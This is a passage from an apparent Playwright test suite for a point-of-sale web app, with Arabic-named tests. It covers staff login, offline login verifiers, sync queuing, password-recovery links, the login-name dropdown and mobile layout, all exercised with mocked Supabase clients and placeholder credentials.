      STF._c={auth:{signInWithPassword:async a=>{si=a;if(mode=='net')throw new TypeError('Failed to fetch');return mode=='bad'?{error:{message:'Invalid login credentials',code:'invalid_credentials'}}:{data:{user:{id:'u1'}},error:null}},signOut:async()=>({})},
        rpc:async n=>({data:['sale','ret','_active'],error:null}),
        from:()=>({select:()=>({eq:()=>({maybeSingle:async()=>({data:{display_name:'سامي',role:'cashier',active:true},error:null})})})})};
      window.SBR=null;
      const s1=await STF.login('Sami ','pass1234');out.l1=[s1.id,s1.name,s1.role,s1.perms.join(),!!s1.off,si.email==await STF.emailOf('sami'),STF.uid];
      await STF.vp;const v=STF.vGet().sami;out.v=[!!v,String(v.h).startsWith('p2$'),v.exp-Date.now()>71.9*3600e3,!JSON.stringify(STF.vGet()).includes('pass1234')];
      mode='bad';out.bad=await STF.login('sami','wrong');
      /* بدون نت: البصمة بتشتغل 72 ساعة */
      mode='net';const s2=await STF.login('sami','pass1234');out.net=[s2.id,!!s2.off,await STF.login('sami','nope'),typeof await STF.login('ghost','pass1234')];
      const L=STF.vGet();L.sami.exp=Date.now()-1;STF.vSet(L);out.exp=/72/.test(await STF.login('sami','pass1234'));
      /* الرفع: kv_batch2 */
      const calls=[],ap=[];let res={ok:true,res:[{c:'invs',id:'i1',data:{no:5}}]};
      const R={cfg:{users:1},applyServer:(c,id,d)=>ap.push([c,id,d&&d.no]),cl:{rpc:async(n,a)=>{calls.push([n,a]);return{data:res,error:null}},
        from:()=>({select:()=>({eq:()=>({eq:()=>({maybeSingle:async()=>({data:null,error:null})})})})})}};
      window.SBR=R;sbQ.ready=true;
      out.r1=await sbRunOp({t:'set',c:'invs',id:'i1',o:{no:4},ts:Date.now()});
      const a1=calls[0][1];out.c1=[calls[0][0],a1.p_ver==ACCP,/^d-/.test(a1.p_dev),!!a1.p_op,'ts' in a1.p_ops[0],JSON.stringify(ap[0]),msg.some(m=>/أصبح رقمها 5/.test(m))];
      await sbRunOp({t:'set',c:'clients',id:'c1',o:{name:'x'},ts:Date.now()-600e3});out.old='ts' in calls[1][1].p_ops[0];
      const bo={t:'batch',k:'K1',ops:[{t:'set',c:'items',id:'a',o:{qty:9},dq:-1,k:'q1'},{t:'del',c:'holds',id:'h1'}]};
      await sbRunOp(bo);const a3=calls[2][1];out.batch=[a3.p_op,a3.p_ops.length,a3.p_ops[0].dq,a3.p_ops[1].t];
      res={ok:false,code:'perm',reason:'no permission'};msg=[];ap.length=0;
      out.perm=[await sbRunOp({t:'set',c:'items',id:'n1',o:{price:1}}),JSON.stringify(ap),JSON.parse(localStorage.getItem('sbrej')).length,msg.some(m=>/صلاحية/.test(m))];
      msg=[];await sbRunOp({t:'set',c:'meta',id:'ui',o:{look:'dk'}});out.quiet=msg.length;
      res={ok:false,code:'auth',reason:'user inactive'};const ea=await sbRunOp({t:'set',c:'clients',id:'c2',o:{}});out.auth=!!ea&&ea.code;
      res={ok:true,res:[]};calls.length=0;await sbRunOp({t:'bk',why:'w'});out.bk=calls[0][0];
      /* الطابور: عمليات موظف ثاني بتستنى */
      sbQ.q=[{t:'set',c:'clients',id:'z',o:{},u:'other',sk:'s1'}];STF.uid='me';calls.length=0;sbQ.run=false;await sbFlush();out.hold=[sbQ.q.length,calls.length];
      STF.uid='other';await sbFlush();out.go=[sbQ.q.length,calls.length&&calls[0][0]];
      /* sbClient بدون جلسة ما بيستعمل كلمة مرور مشتركة */
      const sb0=window.supabase;let sess=null;window.supabase={createClient:()=>({auth:{getSession:async()=>({data:{session:sess}}),signInWithPassword:async()=>{throw new Error('shared pw used')}}})};
      let er='';try{await sbClient(sbCfg())}catch(x){er=x.message}sess={user:{id:'u8',email:'shop@gmail.com'}};let er2='';try{await sbClient(sbCfg())}catch(x){er2=x.message}sess={user:{id:'u9',email:'u-ab@staff.usesellio.com'}};await sbClient(sbCfg());out.cl=[er,er2,STF.uid];window.supabase=sb0;
      toast=ot;window.SBR=null;return out}""")
    assert r['off'] == [False, False], r
    assert r['on'] == [True, True, True], r
    assert r['em'] == ['u-dd3d4189cd9b1d4c4490e39e@staff.usesellio.com'] * 2, r
    assert r['can'] == [True, True, False, False] and r['cdel'] == 0, r
    assert r['l1'] == ['u1', 'سامي', 'cashier', 'sale,ret', False, True, 'u1'], r
    assert r['v'] == [True, True, True, True], r
    assert r['bad'] == '', r
    assert r['net'][:3] == ['u1', True, ''] and r['net'][3] == 'string', r
    assert r['exp'] is True, r
    assert r['r1'] is None and r['c1'] == ['kv_batch2', True, True, True, False, '["invs","i1",5]', True], r
    assert r['old'] is True, r
    assert r['batch'] == ['K1', 2, -1, 'del'], r
    assert r['perm'] == [None, '[["items","n1",null]]', 1, True] and r['quiet'] == 0, r
    assert r['auth'] == 'auth' and r['bk'] == 'backup_take', r
    assert r['hold'] == [1, 0] and r['go'] == [0, 'kv_batch2'], r
    assert r['cl'] == ['login', 'login', 'u9'], r

@test('حساب لكل موظف: شاشة دخول عادية بدون إنشاء مالك ولا رجوع للحساب المشترك (v341)')
def t_staff_cloud_login(pg):
    r = pg.evaluate(r"""async()=>{localStorage.setItem('sbcfg',JSON.stringify({url:'https://x.supabase.co',key:'k',users:1}));
      V.li=false;V.staff=null;V.lgm='';render(true);await new Promise(r=>setTimeout(r,50));
      const q=s=>document.querySelector(s),o=[q('#lg h3').textContent==hello(),q('#lg [data-k=alt]').textContent=='نسيت كلمة المرور؟',!q('#lg [data-k=alt2]'),!q('#lgp2'),
        !/أنشئ حساب المالك|الحساب المشترك/.test(q('#lg').textContent),typeof A.sbusersoff];
      let boot=0,lg=null;const b0=STF.bootstrap,l0=STF.login;STF.bootstrap=async()=>{boot++;return null};
      STF.login=async(u,p)=>{lg=[u,p];return{id:'o1',name:'إياد',role:'owner',perms:['set','users','del']}};
      q('#lgu').value='iyad';q('#lgp').value='longpass1';q('#lg [data-k=ok]').click();await new Promise(r=>setTimeout(r,900));
      o.push(boot,JSON.stringify(lg),V.li,V.staff&&V.staff.id,can('users'));
      STF.bootstrap=b0;STF.login=l0;return o}""")
    assert r[:5] == [True, True, True, True, True] and r[5] == 'undefined', r
    assert r[6] == 0 and r[7] == '["iyad","longpass1"]', r
    assert r[8:] == [True, 'o1', True], r


@test('شاشة الدخول: سهم عند اسم المستخدم بيفتح أسماء الحسابات (v364): الاختيار بالماوس والكيبورد، والأسماء بتنحفظ عالجهاز بدون كلمات مرور، والموقوف ما بيبين')
def t_login_names(pg):
    r = pg.evaluate(r"""async()=>{const o={},q=s=>document.querySelector(s),w=t=>new Promise(r=>setTimeout(r,t)),names=()=>[...document.querySelectorAll('#lg .ku b')].map(x=>x.textContent).join();
      const key=k=>document.dispatchEvent(new KeyboardEvent('keydown',{key:k,bubbles:true,cancelable:true}));
      const out=async()=>{V.li=false;V.staff=null;V.lgm='';render(true);await w(60)};
      ['lgus','lgu','accv','sbcfg'].forEach(k=>localStorage.removeItem(k));
      /* الحسابات المحلية */
      D.meta.staff={on:true,u:1,list:{a:{name:'إياد',role:'manager',h:'x',active:true},b:{name:'سامي',role:'cashier',h:'x',active:true},c:{name:'قديم',role:'cashier',h:'x',active:false}}};
      await out();o.l=[names(),q('#lg .kus').hidden];q('#lg .kdn').click();o.open=[q('#lg .kus').hidden,q('#lg .kdn').getAttribute('aria-expanded')];
      const bx=q('#lg .kus').getBoundingClientRect(),hit=document.elementFromPoint(bx.x+bx.width/2,bx.y+bx.height-25);o.top=!!(hit&&hit.closest('.ku'));
      q('#lgp').value='zz';document.querySelectorAll('#lg .ku')[1].click();o.pick=[q('#lgu').value,q('#lg .kus').hidden,document.activeElement.id,q('#lgp').value];
      q('#lgu').focus();key('ArrowDown');o.k1=[q('#lg .kus').hidden,q('#lg .ku.sel b').textContent];key('ArrowDown');key('Enter');o.k2=[q('#lgu').value,q('#lg .kus').hidden,q('#lg .kmsg').textContent];
      q('#lgu').focus();key('ArrowDown');key('Escape');o.esc=q('#lg .kus').hidden;q('#lg .kdn').click();q('#lg h3').click();o.away=q('#lg .kus').hidden;
      saveUI({lang:'en'});I18N.sync('en');await out();o.en=[...document.querySelectorAll('#lg .ku')].map(x=>x.textContent).join();saveUI({lang:'ar'});I18N.sync('ar');
      /* حسابات السيرفر */
      const l0=STF.login,f0=STF.fn;let who=null,calls=0;STF.login=async()=>who;STF.fn=async a=>{calls++;return{ok:true,users:[{username:'iyad',display_name:'إياد',role:'owner',active:true},{username:'sami',display_name:'سامي',role:'cashier',active:true},{username:'old',display_name:'old',role:'cashier',active:false}]}};
      localStorage.setItem('sbcfg',JSON.stringify({url:'https://x.supabase.co',key:'k',users:1}));
      await out();o.none=!q('#lg .kdn');
      STF.vSet({rami:{h:'HASH',name:'رامي',role:'cashier'}});await out();o.seed=names();
      const go=async(u)=>{q('#lgu').value=u;q('#lgp').value='secretpw1';q('#lg [data-k=ok]').click();await w(900)};
      who={id:'c1',name:'سامي',role:'cashier',perms:['sell']};await go('sami');o.cash=[calls];await out();o.cash.push(names());
      who={id:'o1',name:'إياد',role:'owner',perms:['set','users']};await go('iyad');o.own=[calls];await out();o.own.push(names());o.raw=/secretpw1|HASH/.test(localStorage.getItem('lgus'));
      lgForgot(q('#lg'));o.forgot=!q('#lg .kdn');
      STF.login=l0;STF.fn=f0;['lgus','lgu','accv','sbcfg'].forEach(k=>localStorage.removeItem(k));return o}""")
    assert r['l'] == ['إياد,سامي', True] and r['open'] == [False, 'true'] and r['top'], r
    assert r['pick'] == ['سامي', True, 'lgp', ''], r
    assert r['k1'] == [False, 'سامي'] and r['k2'] == ['إياد', True, ''] and r['esc'] and r['away'], r
    assert r['en'] == 'إياد,سامي', r  # v365: الاسم بس، بدون الدور
    assert r['none'] and r['seed'] == 'rami', r
    assert r['cash'] == [0, 'rami,sami'] and r['own'] == [1, 'iyad,sami'], r
    assert not r['raw'] and r['forgot'], r


@test('«نسيت كلمة المرور» برابط عالإيميل: شاشات الدخول، الرابط بينشال من العنوان قبل Supabase، عميل منفصل، وربط الإيميل من «الحسابات» (v356/v358)')
def t_forgot_pw(pg):
    r = pg.evaluate(r"""async()=>{const o={},ot=toast,msg=[];toast=m=>msg.push(m);const q=s=>document.querySelector(s),w=t=>new Promise(r=>setTimeout(r,t));
      localStorage.setItem('sbcfg',JSON.stringify({url:'https://x.supabase.co/',key:'k',users:1}));sessionStorage.removeItem('sbrec');
      /* الرابط: التوكن بينحفظ والعنوان بيتنظّف؛ رابط منتهي بينحفظ كخطأ؛ أي عنوان ثاني ما بينلمس */
      const p0=location.pathname+location.search;
      history.replaceState(null,'',p0+'#access_token=AT1&expires_in=3600&refresh_token=RT&token_type=bearer&type=recovery');recHash();
      const s1=JSON.parse(sessionStorage.getItem('sbrec')||'null');o.h1=[s1&&s1.t,location.hash];
      history.replaceState(null,'',p0+'#error=access_denied&error_code=otp_expired&error_description=x');recHash();o.h2=[sessionStorage.getItem('sbrec'),location.hash];
      sessionStorage.removeItem('sbrec');history.replaceState(null,'',p0+'#access_token=AT2&type=magiclink');recHash();o.h3=[sessionStorage.getItem('sbrec'),location.hash];
      history.replaceState(null,'',p0);
      const rs0=STF.recSend,rd0=STF.recDone,fn0=STF.fn;let sent=[],done=[],fns=[];
      STF.recSend=async m=>{sent.push(m);return null};
      V.li=false;V.staff=null;V.lgm='';render(true);await w(50);
      o.alt=q('#lg [data-k=alt]').textContent;q('#lg [data-k=alt]').click();await w(30);
      o.f1=[q('#lg h3').textContent,!q('#lgp'),q('#lgu').type,q('#lgu').placeholder,!!q('#lg [data-k=cancel]')];
      q('#lgu').value='bad';q('#lg [data-k=ok]').click();await w(50);o.badm=[q('#lg .kmsg').textContent,sent.length];
      q('#lgu').value=' Iyad@Mail.COM ';q('#lg [data-k=ok]').click();await w(700);
      o.sent=sent.join();o.f2=[q('#lg h3').textContent,!q('#lgu'),!q('#lgp'),!q('#lgc')];
      q('#lg [data-k=alt]').click();await w(30);o.again=[sent.at(-1),msg.includes('انبعت رابط جديد')];
      q('#lg [data-k=ok]').click();await w(700);o.back=q('#lg h3').textContent==hello();
      /* البرنامج انفتح من الرابط: شاشة كلمة مرور جديدة */
      sessionStorage.setItem('sbrec',JSON.stringify({t:'AT1',at:1}));STF.recDone=async p=>{done.push(p);STF.recClear();return{ok:true,username:'iyad'}};
      lgAcc(q('#lg'));await w(30);o.n1=[q('#lg h3').textContent,!q('#lgu'),!!q('#lgp'),!!q('#lgp2'),q('#lgp').placeholder];
      const go=async(p,p2)=>{q('#lgp').value=p;q('#lgp2').value=p2;q('#lg [data-k=ok]').click();await w(60);return q('#lg .kmsg')?q('#lg .kmsg').textContent:''};
      o.e=[await go('short','short'),await go('longpass1','longpass2'),done.length];
      const L=STF.vGet();L.iyad={h:'x'};L.sami={h:'y'};STF.vSet(L);
      q('#lgp').value='longpass1';q('#lgp2').value='longpass1';q('#lg [data-k=ok]').click();await w(700);
      o.done=[done.join(),q('#lg h3').textContent==hello(),q('#lgu').value,'iyad' in STF.vGet(),'sami' in STF.vGet(),msg.some(m=>/تغيّرت كلمة المرور/.test(m))];
      /* رابط منتهي ← رسالة وشاشة «نسيت كلمة المرور» */
      sessionStorage.setItem('sbrec',JSON.stringify({err:'otp_expired'}));lgAcc(q('#lg'));await w(30);
      o.exp=[q('#lg h3').textContent,sessionStorage.getItem('sbrec'),msg.includes(ACCE['bad code'])];
      /* إلغاء شاشة كلمة المرور الجديدة بيمسح الرابط */
      sessionStorage.setItem('sbrec',JSON.stringify({t:'AT1'}));lgAcc(q('#lg'));await w(30);q('#lg [data-k=cancel]').click();await w(30);
      o.cancel=[sessionStorage.getItem('sbrec'),q('#lg h3').textContent==hello()];
      STF.recSend=rs0;STF.recDone=rd0;
      /* عميل الاسترجاع لحاله وبالذاكرة، والرابط بيرجع لنفس الصفحة، والتوكن بيروح بالـ Authorization */
      const sb0=window.supabase;let opt=null,rp=null,inv=null,mode='ok';
      window.supabase={createClient:(u,k,op)=>{opt=[u,k,op.auth];return{auth:{resetPasswordForEmail:async(m,a)=>{rp=[m,a&&a.redirectTo];return mode=='lim'?{error:{code:'over_email_send_rate_limit',message:'email rate limit exceeded'}}:mode=='na'?{error:{code:'email_address_not_authorized',message:'Email address not authorized'}}:{error:null}}},
        functions:{invoke:async(n,a)=>{inv=[n,a.headers,a.body];return mode=='bad'?{data:null,error:{message:'x',context:{json:async()=>({error:'bad code'})}}}:{data:{ok:true,username:'iyad'},error:null}}}}}};
      o.s=[await STF.recSend(' A@B.co '),JSON.stringify(opt),JSON.stringify(rp)];mode='lim';o.s.push(/جرّب بعد شوي/.test(await STF.recSend('a@b.co')));mode='na';o.s.push(/Supabase/.test(await STF.recSend('a@b.co')));
      mode='ok';sessionStorage.setItem('sbrec',JSON.stringify({t:'AT9'}));const c1=await STF.recDone('longpass1');o.c=[JSON.stringify(c1),JSON.stringify(inv),sessionStorage.getItem('sbrec')];
      mode='bad';sessionStorage.setItem('sbrec',JSON.stringify({t:'AT9'}));const c2=await STF.recDone('longpass1');o.c2=[c2.ok,c2.error==ACCE['bad code'],sessionStorage.getItem('sbrec')];
      inv=null;const c3=await STF.recDone('longpass1');o.c3=[c3.ok,inv];
      window.supabase=sb0;
      /* «الحسابات»: زر إيميل الاسترجاع على حساب الداخل بس، وربط بدون كود */
      V.staff={id:'o1',name:'إياد',role:'owner',perms:['set','users']};V.accL=[{user_id:'o1',username:'iyad',display_name:'إياد',role:'owner',active:true,rec:{email:'old@x.co',ok:true}},{user_id:'c1',username:'k',role:'cashier',active:true}];
      const h=accSet();o.acc=[(h.match(/data-a=accrec/g)||[]).length,/data-a=accrec data-id=o1/.test(h),h.includes('old@x.co')];
      STF.fn=async(a,b)=>{fns.push([a,b]);return{ok:true}};
      A.accrec({id:'o1'});o.ask=q('#m input').value;q('#m input').value='bad';q('#m #ok').click();o.askbad=q('#m').style.display;
      q('#m input').value='New@Y.co';q('#m #ok').click();await w(60);o.set=[JSON.stringify(fns[0]),msg.some(m=>/تم ربط الإيميل/.test(m))];
      V.accL=[{user_id:'o1',username:'iyad',role:'owner',active:true,rec:{email:'old@x.co',ok:true}}];fns=[];A.accrec({id:'o1'});q('#m input').value='';q('#m #ok').click();await w(60);o.del=JSON.stringify(fns[0]);
      STF.fn=fn0;V.staff=null;V.accL=null;toast=ot;localStorage.removeItem('sbcfg');sessionStorage.removeItem('sbrec');return o}""")
    assert r['h1'] == ['AT1', ''], r
    assert r['h2'] == ['{"err":"otp_expired"}', ''], r
    assert r['h3'] == [None, '#access_token=AT2&type=magiclink'], r
    assert r['alt'] == 'نسيت كلمة المرور؟', r
    assert r['f1'] == ['نسيت كلمة المرور', True, 'email', 'الإيميل', True], r
    assert r['badm'] == ['اكتب الإيميل صح', 0], r
    assert r['sent'] == 'iyad@mail.com', r
    assert r['f2'] == ['شوف إيميلك', True, True, True], r
    assert r['again'] == ['iyad@mail.com', True] and r['back'] is True, r
    assert r['n1'] == ['كلمة مرور جديدة', True, True, True, 'كلمة المرور الجديدة'], r
    assert r['e'] == ['كلمة المرور 8 أحرف على الأقل', 'كلمتا المرور غير متطابقتين', 0], r
    assert r['done'] == ['longpass1', True, 'iyad', False, True, True], r
    assert r['exp'] == ['نسيت كلمة المرور', None, True], r
    assert r['cancel'] == [None, True], r
    assert r['s'][0] is None and r['s'][3:] == [True, True], r
    assert '"https://x.supabase.co","k"' in r['s'][1] and '"persistSession":false' in r['s'][1] and '"flowType":"implicit"' in r['s'][1] and '"storageKey":"sb-rec"' in r['s'][1], r
    assert r['s'][2].startswith('["a@b.co","') and r['s'][2].endswith('sales.html"]'), r
    assert r['c'] == ['{"ok":true,"username":"iyad"}', '["admin-users",{"Authorization":"Bearer AT9"},{"action":"rec_reset","password":"longpass1"}]', None], r
    assert r['c2'] == [False, True, None], r
    assert r['c3'][0] is False and r['c3'][1] is None, r
    assert r['acc'] == [1, True, True], r
    assert r['ask'] == 'old@x.co' and r['askbad'] == 'flex', r
    assert r['set'] == ['["rec_set",{"email":"new@y.co"}]', True], r
    assert r['del'] == '["rec_del",{}]', r


@test('تفعيل حسابات الموظفين على الجهاز، وما في رجوع للحساب المشترك (v340/v341)')
def t_staff_switch(pg):
    r = pg.evaluate(r"""async()=>{const o={};const st=window.setTimeout,ot=toast;let msg=[];toast=m=>msg.push(m);
      window.setTimeout=(f,t,...a)=>t==700?0:st(f,t,...a);const w=t=>new Promise(r=>st(r,t)),q=s=>document.querySelector(s);
      localStorage.setItem('sbcfg',JSON.stringify({url:'https://x.supabase.co',key:'k',email:'shop@gmail.com',pw:'sharedpw'}));
      window.SBON=true;window.SBOFF=false;sbQ.q=[];const f0=sbFlush;let fl=0;sbFlush=async()=>{fl++};
      sbModal();o.btn=[!!q('#m [data-a=sbusers]'),!q('#m [data-a=sbusersoff]')];
      window.SBOFF=true;A.sbusers();q('#m #ok').click();await w(50);o.off=[JSON.parse(localStorage.getItem('sbcfg')).users||0,msg.some(m=>/إنترنت/.test(m))];
      window.SBOFF=false;A.sbusers();o.txt=!/أنشئ حساب المالك|الحساب المشترك/.test(q('#m').textContent);q('#m #ok').click();await w(80);
      const c1=JSON.parse(localStorage.getItem('sbcfg'));o.on=[c1.users,'pw' in c1,c1.url,c1.email,STF.on()];
      sbModal();o.box=[!q('#m [data-a=sbusersoff]'),!q('#m [data-a=sbsave]'),!q('#m #sbp'),!/الحساب المشترك/.test(q('#m').textContent)];
      o.msg=!ACCE['legacy session needed'].includes('الحساب المشترك');
      sbFlush=f0;window.setTimeout=st;toast=ot;return o}""")
    assert r['btn'] == [True, True], r
    assert r['off'] == [0, True], r
    assert r['txt'] is True, r
    assert r['on'] == [1, False, 'https://x.supabase.co', 'shop@gmail.com', True], r
    assert r['box'] == [True, True, True, True], r
    assert r['msg'] is True, r


@test('جهاز جديد أو ممسوح على usesellio.com بيفتح على شاشة دخول الموظفين مباشرة (v341)')
def t_live_cfg(pg):
    r = pg.evaluate(r"""()=>{const mk=v=>{const m={};if(v!==undefined)m.sbcfg=v;return{getItem:k=>k in m?m[k]:null,setItem:(k,x)=>{m[k]=String(x)},m}};
      const run=(h,v)=>{const s=mk(v);liveCfg(h,s);return s.m.sbcfg===undefined?null:JSON.parse(s.m.sbcfg)};
      const o={};
      const n=run('usesellio.com');o.fresh=[n.url==LIVESB,n.key==LIVEKEY,n.users,'pw' in n];
      o.www=run('www.usesellio.com').users;
      const old=run('usesellio.com',JSON.stringify({url:LIVESB+'/',key:'K1',email:'a@b.c',pw:'x'}));o.old=[old.users,'pw' in old,old.key,old.email,old.url==LIVESB];
      const keep=JSON.stringify({url:LIVESB,key:'K2',users:1});const s=mk(keep);liveCfg('usesellio.com',s);o.keep=s.m.sbcfg===keep;
      o.other=run('usesellio.com',JSON.stringify({url:'https://other.supabase.co',key:'k'})).users||0;
      o.local=run('localhost');o.gh=run('iyadoo.github.io');
      const st=window.STAGING;window.STAGING=true;o.stg=run('usesellio.com');window.STAGING=st;
      o.anon=JSON.parse(atob(LIVEKEY.split('.')[1])).role;
      return o}""")
    assert r['fresh'] == [True, True, 1, False], r
    assert r['www'] == 1, r
    assert r['old'] == [1, False, 'K1', 'a@b.c', True], r
    assert r['keep'] is True and r['other'] == 0, r
    assert r['local'] is None and r['gh'] is None and r['stg'] is None, r
    assert r['anon'] == 'anon', r

@test('الجوال: شريط تنقل تحت حسب الصلاحية، شاشة بيع مضغوطة وزر الدفع ثابت فوق الشريط، والكمبيوتر زي ما هو (v343)')
def t_phone_layout(pg):
    r = pg.evaluate(r"""async()=>{const q=s=>document.querySelector(s),cs=s=>getComputedStyle(q(s)),w=t=>new Promise(r=>setTimeout(r,t));
      V.li=true;V.tab='pos';V.staff=null;render(true);await w(50);const o={};
      o.desk=[cs('#snv .snv-tb').display,cs('#snv .snv-rail').display];return o}""")
    assert r['desk'] == ['none', 'flex'], r
    pg.set_viewport_size({'width': 390, 'height': 844})
    r = pg.evaluate(r"""async()=>{const q=s=>document.querySelector(s),cs=s=>getComputedStyle(q(s)),w=t=>new Promise(r=>setTimeout(r,t));
      V.li=true;V.tab='pos';V.staff=null;A.add({id:'a'});render(true);await w(700);const o={};
      const ids=()=>[...document.querySelectorAll('#snv .snv-tb [data-a]')].map(b=>b.dataset.id||b.dataset.a).join();
      o.tb=[cs('#snv .snv-tb').display,cs('#snv .snv-tb').position,cs('#snv .snv-rail').display,ids()];
      o.cur=q('#snv .snv-tb .cur')&&q('#snv .snv-tb .cur').dataset.id;
      const ft=q('.pr .ft').getBoundingClientRect(),tb=q('#snv .snv-tb').getBoundingClientRect();
      o.ft=[cs('.pr .ft').position,Math.round(ft.bottom)<=Math.round(tb.top),Math.round(innerHeight-tb.bottom)];
      o.qa=Math.max(...[...document.querySelectorAll('.pos .qa button')].map(b=>b.getBoundingClientRect().height))<=48;
      o.hide=[!q('#main>.gbk')||cs('#main>.gbk').display=='none',cs('.pos .sbr .cst').display];
      o.toast=cs('#t').top;
      /* الكاشير بيشوف بس الشاشات المسموحة إله */
      D.meta.staff={on:true,u:1,list:{c:{name:'ك',role:'cashier',h:'y',n:4,active:true}}};V.staff={id:'c',name:'ك',role:'cashier'};render(true);await w(50);o.cash=ids();
      V.staff=null;D.meta.staff=null;
      /* «القائمة» بتفتح القائمة الكاملة */
      q('#snv .snv-tb [data-a=snt]').click();await w(50);o.menu=q('#snv').classList.contains('open');A.snc&&A.snc();snSet(false);
      return o}""")
    pg.set_viewport_size({'width': 1280, 'height': 720})
    assert r['tb'] == ['flex', 'fixed', 'none', 'home,pos,inv,items,snt'], r
    assert r['cur'] == 'pos', r
    assert r['ft'][0] == 'fixed' and r['ft'][1] is True and r['ft'][2] == 8, r
    assert r['qa'] is True and r['hide'] == [True, 'none'], r
    assert r['toast'] != 'auto', r
    assert r['cash'] == 'home,pos,inv,box,snt', r
    assert r['menu'] is True, r


@test('جوال فاتح البرنامج بوضع «موقع للكمبيوتر» بينعرف (v343)')
def t_desk_on_phone(pg):
    r = pg.evaluate(r"""()=>{const mm=window.matchMedia,sc=Object.getOwnPropertyDescriptor(window,'screen'),iw=Object.getOwnPropertyDescriptor(window,'innerWidth');
      const set=(coarse,sw,w)=>{window.matchMedia=x=>({matches:/coarse/.test(x)?coarse:mm(x).matches});
        Object.defineProperty(window,'screen',{value:{width:sw,height:sw*2},configurable:true});Object.defineProperty(window,'innerWidth',{value:w,configurable:true})};
      const o=[];set(true,390,980);o.push(deskOnPhone());set(true,390,390);o.push(deskOnPhone());set(false,1366,1366);o.push(deskOnPhone());set(true,800,1280);o.push(deskOnPhone());
      window.matchMedia=mm;delete window.screen;delete window.innerWidth;if(sc)Object.defineProperty(window,'screen',sc);if(iw)Object.defineProperty(window,'innerWidth',iw);return o}""")
    assert r == [True, False, False, False], r


@test('الدخول صار أسرع: نفس الحساب بيجيب اللي تغيّر بس بدل تنزيل كل الفواتير، حساب ثاني بينزّل الكل، بصمة الدخول ما بتأخر، والشاشة اللي ورا الدخول ما بتنرسم (v342)')
def t_login_fast(pg):
    r = pg.evaluate(r"""async()=>{const w=ms=>new Promise(r=>setTimeout(r,ms));const now=Date.now();const o={};
      const mk=(log)=>{const q=(sel)=>{const st={sel,ops:[]};const p=new Proxy(function(){},{get:(t,k)=>k=='then'?(ok)=>{log.push(st.sel);ok(st.sel=='id,data'?{data:[],error:null}:
          {data:st.ops.some(o=>o[0]=='range'&&o[1][0]>0)?[]:[{coll:'invs',id:'b',data:{no:2,total:5},updated_at:new Date().toISOString()}],error:null})}:(...args)=>{st.ops.push([k,args]);return p},apply:()=>p});return p};
        return {from:()=>({select:s=>q(s)}),rpc:async()=>({data:null,error:null}),channel:()=>({on(){return this},subscribe(){return this}}),auth:{getSession:async()=>({data:{session:{}}})}}};
      window.__idbOK=false;const run=async(owner,uid,fullAgo)=>{localStorage.setItem('sbcache',JSON.stringify({invs:{a:{no:1,total:3}},items:{x:{name:'X'}},__ts:now-3600e3}));window.__idbC=null;
        localStorage.setItem('sbfull',String(now-fullAgo));localStorage.setItem('sbfulluid',owner);
        const R={cl:null,cfg:{}};window.SBR=R;sbQ.q=[];sbQ.ready=true;const db2=sbDb(R);let got={};
        for(const c of ['invs','items'])db2.collection(c).onSnapshot(s=>{got[c]=s.docs.map(d=>d.id).sort().join()},()=>{});await w(100);
        const log=[];R.cl=mk(log);STF.uid=uid;await R.sync(uid);const n1=log[0];await w(600);
        return [n1,log.filter(x=>/updated_at/.test(x)).length,log.filter(x=>x=='id,data').length,got.invs,localStorage.getItem('sbfulluid')]};
      o.same=await run('o1','o1',3600e3);o.other=await run('o1','c2',3600e3);o.due=await run('o1','o1',2*864e5);
      const R0=window.SBR;let sy=null;R0.sync=async u=>{sy=u};STF.uid='o9';await STF.attach(R0.cl);o.att=sy;
      const c0=STF.cl,v0=STF.vSave;let vs=0;STF.vSave=()=>{vs++;return new Promise(()=>{})};const a0=STF.attach;STF.attach=async()=>{};
      STF.cl=async()=>({auth:{signInWithPassword:async()=>({data:{user:{id:'o1'}},error:null})},rpc:async()=>({data:['_active','set'],error:null}),
        from:()=>({select:()=>({eq:()=>({maybeSingle:async()=>({data:{display_name:'إياد',role:'owner',active:true},error:null})})})})});
      const lr=await Promise.race([STF.login('iyad','pw123456'),w(1500).then(()=>'stuck')]);o.login=[lr&&lr.id,vs];
      STF.cl=c0;STF.vSave=v0;STF.attach=a0;
      localStorage.setItem('sbcfg',JSON.stringify({url:'https://x.supabase.co',key:'k',users:1}));V.li=false;V.staff=null;V.lgm='';render(true);await w(50);const m=document.querySelector('#main');m.innerHTML='<i id=zz></i>';render(true);
      o.main=[!!document.querySelector('#main #zz'),getComputedStyle(document.querySelector('#lg')).display];
      const u=document.querySelector('#lgu')||document.querySelector('#lgp');const f=u.closest('.kf');u.value='a';u.dispatchEvent(new Event('input',{bubbles:true}));o.ty=f.classList.contains('ty');
      localStorage.removeItem('sbcache');localStorage.removeItem('sbfull');localStorage.removeItem('sbfulluid');return o}""")
    assert 'updated_at' in r['same'][0] and r['same'][1] >= 1 and r['same'][2] == 0 and 'b' in r['same'][3], r
    assert r['other'][0] == 'id,data' and r['other'][1] == 0 and r['other'][2] == 2 and r['other'][4] == 'c2', r
    assert 'updated_at' in r['due'][0] and r['due'][1] >= 1 and r['due'][2] == 2, r
    assert r['att'] == 'o9', r
    assert r['login'] == ['o1', 1], r
    assert r['main'] == [True, 'flex'], r
    assert r['ty'] is False, r


@test('التحديث على التلفون: بيعرف النسخة اللي شغّالة فعلاً، و«التحديثات» فيها النسختين وزر «تحديث الآن» (v345)')
def t_web_update(pg):
    r = pg.evaluate(r"""async()=>{const w=t=>new Promise(r=>setTimeout(r,t));const o={};
      o.dec=[updDecide(343,345,0,true),updDecide(343,345,345,true),updDecide(345,345,345,true),updDecide(343,345,0,false),updDecide(0,345,0,false)];
      o.run=[window.__runVer instanceof Promise,await window.__runVer,await cacheVer()];
      const L=window.LOCAL;window.LOCAL=false;window.__appVer=343;window.__appNet=345;await updModal();await w(30);
      const m=document.querySelector('#m');o.txt=m.querySelector('#updm').textContent;o.btn=!!m.querySelector('[data-a=updweb]');
      o.up=typeof window.updNow;m.style.display='none';m.innerHTML='';window.LOCAL=L;delete window.__appVer;delete window.__appNet;return o}""")
    assert r['dec'] == ['chk', 'btn', 'none', 'btn', 'btn'], r
    assert r['run'] == [True, 0, 0], r
    assert '343' in r['txt'] and '345' in r['txt'] and 'يوجد تحديث' in r['txt'], r
    assert r['btn'] is True and r['up'] == 'function', r


@test('سفاري الآيفون بوضع «موقع سطح المكتب»: التنبيه بيشرح طريقة سفاري (aA)، وكروم (⋮) زي ما هو (v345)')
def t_desk_safari(pg):
